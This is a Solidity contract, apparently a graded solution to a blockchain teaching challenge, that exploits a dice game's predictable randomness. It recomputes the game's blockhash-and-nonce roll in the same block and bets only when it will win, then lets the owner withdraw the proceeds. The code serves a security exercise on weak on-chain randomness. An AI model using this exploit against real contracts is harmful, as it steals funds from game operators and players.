pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    function riggedRoll() public {
        uint256 bet = 0.002 ether;
        if (address(this).balance < bet) revert NotEnoughETH(bet, address(this).balance);

        // Same formula as DiceGame.rollTheDice(); both run in the same block, so the result is identical.
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: bet }();
    }

    function withdraw(address _addr, uint256 _amount) public onlyOwner {
        if (_amount > address(this).balance) revert InsufficientBalance(_amount, address(this).balance);
        (bool ok, ) = _addr.call{ value: _amount }("");
        require(ok, "Withdraw failed");
    }

    receive() external payable {}
}